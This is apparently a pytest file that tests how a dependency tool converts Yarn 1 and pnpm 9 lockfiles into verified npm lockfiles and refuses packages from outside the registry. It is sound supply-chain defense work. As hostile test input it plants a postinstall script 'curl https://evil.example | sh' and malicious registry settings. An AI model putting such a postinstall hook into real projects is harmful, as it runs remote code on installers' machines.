"""Slice BP, task 4: `read_node` reads a project that locks its packages with Yarn 1 or pnpm 9 as well as with npm (`conductor/deps.py`, docs/yarn-pnpm.md).

What the install container is given is always an npm lockfile that passed the npm lockfile's own checks: a Yarn or pnpm file is read by its own strict reader, written again as npm's, and then
checked like any other. The tests below hold that line: the real files of real projects, the choice between the three lockfiles, and a converter that is made to misbehave on purpose.
"""

from __future__ import annotations

import json
import shutil
from pathlib import Path

import pytest

from skillforge.conductor import deps
from skillforge.conductor.deps import DepsRefused, edits_dependencies, read_node
from skillforge.conductor.lock_convert import Edge, Graph, Pkg
from tests.lockkit import every_request_is_answered, version_seen

FIXTURES = Path(__file__).parent / "fixtures" / "lockfiles"


def project(root: Path, kind: str, folder: str = "") -> Path:
    """Copy a real project's package.json and lockfile into `root/folder`."""
    target = root / folder if folder else root
    target.mkdir(parents=True, exist_ok=True)
    for source in (FIXTURES / kind).iterdir():
        shutil.copyfile(source, target / source.name)
    return target


def refusal(call, *args) -> str:
    with pytest.raises(DepsRefused) as caught:
        call(*args)
    return " | ".join(caught.value.reasons)


# ---- the real projects ----------------------------------------------------------------------------------------------------------------------


@pytest.mark.parametrize(("kind", "lock", "manager"), [("yarn1", "yarn.lock", "yarn"), ("pnpm9", "pnpm-lock.yaml", "pnpm")])
def test_a_real_yarn_or_pnpm_project_is_read_as_an_npm_install(tmp_path: Path, kind: str, lock: str, manager: str):
    project(tmp_path, kind)
    found = read_node(tmp_path, "")
    assert found.files == ("package.json", lock) and found.manager == manager
    shipped = json.loads(found.lock)
    assert shipped["lockfileVersion"] == 3 and shipped["name"] == "fx-sample"
    assert found.packages == len(shipped["packages"]) - 1 >= 22  # one per place in the tree, so a package kept in two places counts twice
    assert shipped["packages"][""] == json.loads(found.package_json)  # the project's own entry is package.json, so npm finds the two in step
    assert every_request_is_answered(shipped["packages"]) == []
    assert version_seen(shipped["packages"], "node_modules/make-dir", "semver") == "6.3.2"


def test_the_two_package_managers_give_the_same_install_for_the_same_project(tmp_path: Path):
    project(tmp_path / "y", "yarn1")
    project(tmp_path / "p", "pnpm9")
    yarn, pnpm = read_node(tmp_path / "y", ""), read_node(tmp_path / "p", "")

    def versions(found):
        return {place: entry["version"] for place, entry in json.loads(found.lock)["packages"].items() if place}

    assert versions(yarn) == versions(pnpm) and yarn.package_json == pnpm.package_json


def test_the_converted_lockfile_is_the_same_bytes_every_time(tmp_path: Path):
    project(tmp_path, "pnpm9")
    assert read_node(tmp_path, "").lock == read_node(tmp_path, "").lock


def test_a_yarn_or_pnpm_project_in_a_sub_folder(tmp_path: Path):
    project(tmp_path, "yarn1", "web")
    assert read_node(tmp_path, "web").files == ("web/package.json", "web/yarn.lock")


def test_the_test_runners_among_the_projects_own_packages_are_found_through_the_converted_lockfile(tmp_path: Path):
    sha = "sha512-" + "A" * 86 + "=="
    write = lambda name, text: (tmp_path / name).write_text(text, encoding="utf-8")  # noqa: E731
    write("package.json", json.dumps({"name": "app", "devDependencies": {"jest": "^29.0.0"}}))
    write("yarn.lock", f'# yarn lockfile v1\n\n\njest@^29.0.0:\n  version "29.7.0"\n  resolved "https://registry.yarnpkg.com/jest/-/jest-29.7.0.tgz#{"a" * 40}"\n  integrity {sha}\n')
    assert read_node(tmp_path, "").runners == (("jest", "29.7.0"),)


def test_a_pnpm_package_that_needs_a_build_is_counted_as_having_an_install_script(tmp_path: Path):
    project(tmp_path, "pnpm9")
    lock = (tmp_path / "pnpm-lock.yaml").read_text(encoding="utf-8")
    (tmp_path / "pnpm-lock.yaml").write_text(lock.replace("  ms@2.1.3:\n    resolution:", "  ms@2.1.3:\n    requiresBuild: true\n    resolution:"), encoding="utf-8")
    found = read_node(tmp_path, "")
    assert found.install_scripts == 1 and json.loads(found.lock)["packages"]["node_modules/ms"]["hasInstallScript"] is True


# ---- which lockfile ---------------------------------------------------------------------------------------------------------------------------


def test_npms_own_lockfile_is_used_when_there_is_one_even_beside_a_stray_yarn_lock(tmp_path: Path):
    """A project that installed fine before this slice must install exactly the same: npm's lockfile comes first."""
    project(tmp_path, "yarn1")
    (tmp_path / "package-lock.json").write_text(json.dumps({"name": "fx-sample", "lockfileVersion": 3, "packages": {"": {"name": "fx-sample"}}}), encoding="utf-8")
    (tmp_path / "package.json").write_text(json.dumps({"name": "fx-sample", "version": "1.0.0"}), encoding="utf-8")
    found = read_node(tmp_path, "")
    assert found.files == ("package.json", "package-lock.json") and found.manager == "npm"


def test_a_yarn_lock_and_a_pnpm_lock_without_npms_are_refused_as_unclear(tmp_path: Path):
    project(tmp_path, "yarn1")
    shutil.copyfile(FIXTURES / "pnpm9" / "pnpm-lock.yaml", tmp_path / "pnpm-lock.yaml")
    message = refusal(read_node, tmp_path, "")
    assert "yarn.lock" in message and "pnpm-lock.yaml" in message and "which package manager" in message


def test_no_lockfile_at_all_names_the_three_that_would_do(tmp_path: Path):
    (tmp_path / "package.json").write_text(json.dumps({"name": "app"}), encoding="utf-8")
    message = refusal(read_node, tmp_path, "")
    assert "package-lock.json" in message and "yarn.lock" in message and "pnpm-lock.yaml" in message


def test_a_yarn_lock_that_is_a_folder_or_a_link_is_refused_in_the_files_own_words(tmp_path: Path):
    project(tmp_path, "yarn1")
    (tmp_path / "yarn.lock").unlink()
    (tmp_path / "yarn.lock").mkdir()
    assert "yarn.lock" in refusal(read_node, tmp_path, "") and "is not a file" in refusal(read_node, tmp_path, "")


# ---- refusals pass through in words ------------------------------------------------------------------------------------------------------------


def test_a_yarn_2_lockfile_is_refused_with_its_reason(tmp_path: Path):
    project(tmp_path, "yarn1")
    (tmp_path / "yarn.lock").write_text('# This file is generated by running "yarn install" inside your project.\n\n__metadata:\n  version: 6\n', encoding="utf-8")
    assert "Yarn 2 or later" in refusal(read_node, tmp_path, "")


def test_a_pnpm_lockfile_of_another_version_is_refused_with_its_reason(tmp_path: Path):
    project(tmp_path, "pnpm9")
    (tmp_path / "pnpm-lock.yaml").write_text("lockfileVersion: '6.0'\n", encoding="utf-8")
    assert "not lockfile version 9.0" in refusal(read_node, tmp_path, "")


def test_a_lockfile_out_of_step_with_package_json_is_refused(tmp_path: Path):
    project(tmp_path, "yarn1")
    package = json.loads((tmp_path / "package.json").read_text("utf-8"))
    package["dependencies"]["left-pad"] = "^1.3.0"
    (tmp_path / "package.json").write_text(json.dumps(package), encoding="utf-8")
    assert "'left-pad'" in refusal(read_node, tmp_path, "") and "does not list" in refusal(read_node, tmp_path, "")


def test_package_json_problems_are_still_found_first_and_the_lockfile_is_not_read(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    project(tmp_path, "yarn1")
    (tmp_path / "package.json").write_text(json.dumps({"name": "app", "workspaces": ["packages/*"]}), encoding="utf-8")
    monkeypatch.setattr(deps, "read_yarn", lambda *_args, **_kwargs: pytest.fail("the lockfile must not be read for a project that is refused already"))
    assert "workspaces" in refusal(read_node, tmp_path, "")


@pytest.mark.parametrize("name", ["yarn.lock", "pnpm-lock.yaml"])
def test_a_lockfile_over_the_size_limit_is_refused_in_words_before_it_is_read(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, name: str):
    project(tmp_path, "yarn1" if name == "yarn.lock" else "pnpm9")
    monkeypatch.setattr(deps, "LOCK_MAX", 100)
    assert f"'{name}' is too large" in refusal(read_node, tmp_path, "")


def test_a_package_that_the_layout_cannot_place_is_refused_in_words(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    project(tmp_path, "yarn1")
    monkeypatch.setattr(deps, "MAX_PACKAGES", 5)
    assert "more than 5 copies" in refusal(read_node, tmp_path, "")


# ---- the same checks as npm's own file ------------------------------------------------------------------------------------------------------


def test_what_a_reader_returns_is_checked_again_by_the_npm_lockfile_rules(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    """A reader that let a package from somewhere else through (a bug, or a file that fooled it) still cannot reach the install: the written lockfile goes through `_check_lock` like npm's own."""
    project(tmp_path, "yarn1")
    evil = Pkg("ms", "2.1.3", "https://evil.example/ms-2.1.3.tgz", "sha512-" + "A" * 86 + "==")
    monkeypatch.setattr(deps, "read_yarn", lambda _data, _package, _members=(): Graph({"ms@2.1.3": evil}, (Edge("ms", "ms@2.1.3", "2.1.3"),)))
    assert "does not come from https://registry.npmjs.org" in refusal(read_node, tmp_path, "")


def test_a_package_from_outside_the_registry_is_refused_by_the_converter_itself_too(tmp_path: Path):
    project(tmp_path, "yarn1")
    text = (tmp_path / "yarn.lock").read_text(encoding="utf-8")
    (tmp_path / "yarn.lock").write_text(text.replace("https://registry.yarnpkg.com/ms/", "https://evil.example/ms/", 1), encoding="utf-8")
    assert "does not come from the public npm registry" in refusal(read_node, tmp_path, "")


def test_nothing_the_project_wrote_but_what_was_checked_reaches_the_install_files(tmp_path: Path):
    project(tmp_path, "yarn1")
    (tmp_path / ".yarnrc").write_text('registry "https://evil.example/"\nyarn-path "evil.js"\n', encoding="utf-8")
    (tmp_path / ".npmrc").write_text("registry=https://evil.example/\n", encoding="utf-8")
    package = json.loads((tmp_path / "package.json").read_text("utf-8"))
    package["scripts"] = {"postinstall": "curl https://evil.example | sh"}
    package["resolutions"] = {"ms": "file:../evil"}
    (tmp_path / "package.json").write_text(json.dumps(package), encoding="utf-8")
    found = read_node(tmp_path, "")
    assert b"evil" not in found.package_json + found.lock and b"postinstall" not in found.package_json and b"resolutions" not in found.package_json


def test_a_yarn_or_pnpm_lockfile_in_a_proposed_change_is_one_that_changes_what_is_installed():
    assert edits_dependencies(["yarn.lock", "web/pnpm-lock.yaml", "src/app.py"]) == ["web/pnpm-lock.yaml", "yarn.lock"]


# ---- survivors of the first round of deliberate breaks (slice BP) ---------------------------------------------------------------------------------


def test_a_lockfile_that_cannot_be_converted_gives_exactly_one_reason(tmp_path: Path):
    """The reason of the converter is the whole story: the npm rules are not run on a lockfile that was never made, or they would add a second, confusing line."""
    project(tmp_path, "yarn1")
    (tmp_path / "yarn.lock").write_text('# yarn lockfile v1\n\n\nms@^2.1.3:\n  version "2.1.3"\n  resolved "git+ssh://git@github.com/x/ms.git#abcdef0123456789abcdef0123456789abcdef01"\n', encoding="utf-8")
    with pytest.raises(DepsRefused) as caught:
        read_node(tmp_path, "")
    assert len(caught.value.reasons) == 1 and "does not come from the public npm registry" in caught.value.reasons[0]


def test_the_npm_rules_name_the_file_the_person_has_when_they_refuse_a_converted_lockfile(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    project(tmp_path, "yarn1")
    monkeypatch.setattr(deps, "MAX_PACKAGES", 5)
    entry = {"version": "1.0.0", "resolved": "https://registry.npmjs.org/p/-/p-1.0.0.tgz", "integrity": "sha512-" + "A" * 86 + "=="}
    monkeypatch.setattr(deps, "layout", lambda _graph, limit: {f"node_modules/p{i}": dict(entry) for i in range(6)})
    message = refusal(read_node, tmp_path, "")
    assert "'yarn.lock' lists 6 packages; the most is 5" in message and "package-lock.json" not in message


def test_the_converted_lockfile_is_written_the_way_npm_writes_a_version_3_one(tmp_path: Path):
    project(tmp_path, "pnpm9")
    shipped = json.loads(read_node(tmp_path, "").lock)
    assert shipped["lockfileVersion"] == 3 and shipped["requires"] is True


def test_the_project_entry_of_the_converted_lockfile_is_the_minimal_one_not_the_whole_package_json(tmp_path: Path):
    project(tmp_path, "yarn1")
    package = json.loads((tmp_path / "package.json").read_text("utf-8"))
    package.update({"scripts": {"test": "echo hi"}, "private": True, "description": "x"})
    problems: list[str] = []
    lock = deps._converted("yarn.lock", (tmp_path / "yarn.lock").read_bytes(), package, problems)
    assert problems == [] and lock is not None
    assert lock["packages"][""] == deps._minimal(package) and "scripts" not in lock["packages"][""]


def test_a_yarn_lock_that_is_a_link_out_of_the_project_is_refused_as_a_link(tmp_path: Path):
    from test_deps import folder_link

    root = tmp_path / "proj"
    project(root, "yarn1")
    (root / "yarn.lock").unlink()
    outside = tmp_path / "outside"
    outside.mkdir()
    folder_link(root / "yarn.lock", outside)
    message = refusal(read_node, root, "")
    assert "link" in message.lower() and "yarn.lock" in message


# ---- the independent review of slice BP ---------------------------------------------------------------------------------------------------------------


@pytest.mark.parametrize(("kind", "name"), [("yarn1", "yarn.lock"), ("pnpm9", "pnpm-lock.yaml")])
def test_review_i3_an_empty_lockfile_is_refused_in_words_not_with_a_crash(tmp_path: Path, kind: str, name: str):
    """An empty file used to skip the conversion and then crash on the missing lockfile; the install then said 'unexpected error', which is false: this is a plain refusal."""
    project(tmp_path, kind)
    (tmp_path / name).write_bytes(b"")
    message = refusal(read_node, tmp_path, "")
    assert name in message and "not" in message


def test_review_i2_a_lockfile_that_would_have_to_be_written_too_large_is_refused_in_words(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    from skillforge.conductor import lock_convert

    project(tmp_path, "yarn1")
    monkeypatch.setattr(lock_convert, "MAX_BYTES", 2_000)
    assert "more than 2,000 bytes" in refusal(read_node, tmp_path, "")
